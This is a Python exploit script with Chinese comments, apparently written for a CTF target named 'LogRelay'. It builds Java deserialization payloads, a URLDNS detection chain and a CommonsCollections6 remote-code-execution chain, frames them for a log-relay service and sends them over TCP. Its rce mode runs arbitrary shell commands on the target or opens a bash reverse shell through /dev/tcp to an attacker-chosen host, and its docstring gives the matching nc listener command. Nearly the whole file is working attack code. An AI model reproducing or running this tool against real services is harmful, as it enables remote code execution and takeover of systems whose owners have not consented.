#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""logrelay.py -- LogRelay CTF 攻击工具（纯 Python，无 JVM / ysoserial）。

模式：
  build   --chain detect|rce -o FILE              只构造 payload
  detect  -t HOST [-p PORT] --oob DOMAIN           URLDNS 检测（OOB DNS）
  rce     -t HOST [-p PORT] -c CMD                 在目标上执行命令（无回显）
  rce     -t HOST [-p PORT] --lhost H --lport P    反弹 shell 到 H:P（不自带监听）
  wrap    -t HOST [-p PORT] --gadget FILE          包装任意序列化 gadget

反弹 shell 用法（监听请自己开，工具不会自动监听）：
  # 终端 1：先开监听
  nc -lvnp 4444
  # 终端 2：发送 payload
  python3 tools/logrelay.py rce -t 127.0.0.1 -p 5514 \
      --lhost host.docker.internal --lport 4444
"""

import argparse
import socket
import sys

from envelope import log_event_proxy
from chains import cc6, urldns
from jser import MAGIC, frame


def build_payload(mode, value):
    if mode == "detect":
        inner = urldns(value)
        tag = "URLDNS"
    elif mode == "rce":
        inner = cc6(value)
        tag = "CC6"
    elif mode == "wrap":
        inner = value
        tag = "gadget"
    else:
        raise SystemExit("unknown mode")
    return frame(MAGIC + log_event_proxy(inner)), tag


def send(host, port, payload):
    with socket.create_connection((host, port), timeout=10) as s:
        s.sendall(payload)
        try:
            s.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def write_out(path, payload, tag):
    with open(path, "wb") as f:
        f.write(payload)
    print(f"[+] {tag} payload written: {path} ({len(payload)} bytes)")


def main():
    ap = argparse.ArgumentParser(description="LogRelay CTF exploit (LG01 framing)")
    sub = ap.add_subparsers(dest="mode", required=True)

    b = sub.add_parser("build", help="only build a payload")
    b.add_argument("--chain", choices=["detect", "rce"], required=True,
                   help="payload type to build")
    b.add_argument("--oob", help="OOB DNS host (detect)")
    b.add_argument("-c", "--cmd", help="shell command (rce)")
    b.add_argument("-o", "--out", required=True)

    d = sub.add_parser("detect", help="URLDNS detection via OOB DNS")
    d.add_argument("-t", "--target", required=True)
    d.add_argument("-p", "--port", type=int, default=5514)
    d.add_argument("--oob", required=True)
    d.add_argument("-o", "--out", help="write framed payload to file instead of sending")

    r = sub.add_parser("rce", help="CC6 RCE (command or reverse shell)")
    r.add_argument("-t", "--target", required=True)
    r.add_argument("-p", "--port", type=int, default=5514)
    r.add_argument("-c", "--cmd", help="command to run (not needed with --lhost)")
    r.add_argument("--lhost", help="reverse shell target host (you open the listener)")
    r.add_argument("--lport", type=int, default=4444, help="reverse shell target port")
    r.add_argument("--shell", choices=["sh", "cmd"], default="sh",
                   help="target shell style (default sh; cmd for Windows test)")
    r.add_argument("-o", "--out", help="write framed payload to file instead of sending")

    w = sub.add_parser("wrap", help="wrap an arbitrary serialized gadget")
    w.add_argument("-t", "--target", required=True)
    w.add_argument("-p", "--port", type=int, default=5514)
    w.add_argument("--gadget", required=True, help="file with serialized gadget, '-' for stdin")
    w.add_argument("-o", "--out", help="write framed payload to file instead of sending")

    args = ap.parse_args()

    if args.mode == "build":
        if args.chain == "detect":
            value = args.oob
        else:
            if not args.cmd:
                raise SystemExit("build --chain rce requires -c CMD")
            value = ["/bin/sh", "-c", args.cmd]
        payload, tag = build_payload(args.chain, value)
        write_out(args.out, payload, tag)
        return

    if args.mode == "detect":
        value = args.oob
    elif args.mode == "rce":
        if args.shell == "cmd":
            if args.lhost:
                raise SystemExit("--shell cmd cannot reverse-connect; use --shell sh "
                                 "or plain -c CMD")
            if not args.cmd:
                raise SystemExit("rce --shell cmd requires -c CMD")
            value = ["cmd.exe", "/c", args.cmd]
        elif args.lhost:
            # 外层 /bin/sh 是 dash：/dev/tcp 是 bash 的虚拟路径，必须整段交给 bash 解析
            shell_cmd = "bash -i >& /dev/tcp/%s/%s 0>&1" % (args.lhost, args.lport)
            value = ["/bin/sh", "-c", "bash -c '%s'" % shell_cmd]
        else:
            if not args.cmd:
                raise SystemExit("rce requires -c CMD (or --lhost/--lport for a reverse shell)")
            value = ["/bin/sh", "-c", args.cmd]
    else:  # wrap
        if args.gadget == "-":
            value = sys.stdin.buffer.read()
        else:
            with open(args.gadget, "rb") as f:
                value = f.read()
        if value[:2] != b"\xac\xed":
            raise SystemExit("gadget file is not a Java serialization stream (AC ED)")

    payload, tag = build_payload(args.mode, value)

    if args.out:
        write_out(args.out, payload, tag)
        return

    print(f"[*] sending {tag} to {args.target}:{args.port}")
    send(args.target, args.port, payload)
    print("[+] fired (receiver is silent; check /health counters or your listener)")

    if args.mode == "rce" and args.lhost:
        print(f"[*] reverse shell command: bash -c 'bash -i >& /dev/tcp/{args.lhost}/{args.lport} 0>&1'")
        print(f"[*] reverse shell payload sent to {args.target}; "
              f"expect a connection from the target to {args.lhost}:{args.lport} "
              f"(make sure nc -lvnp {args.lport} is already running)")


if __name__ == "__main__":
    main()
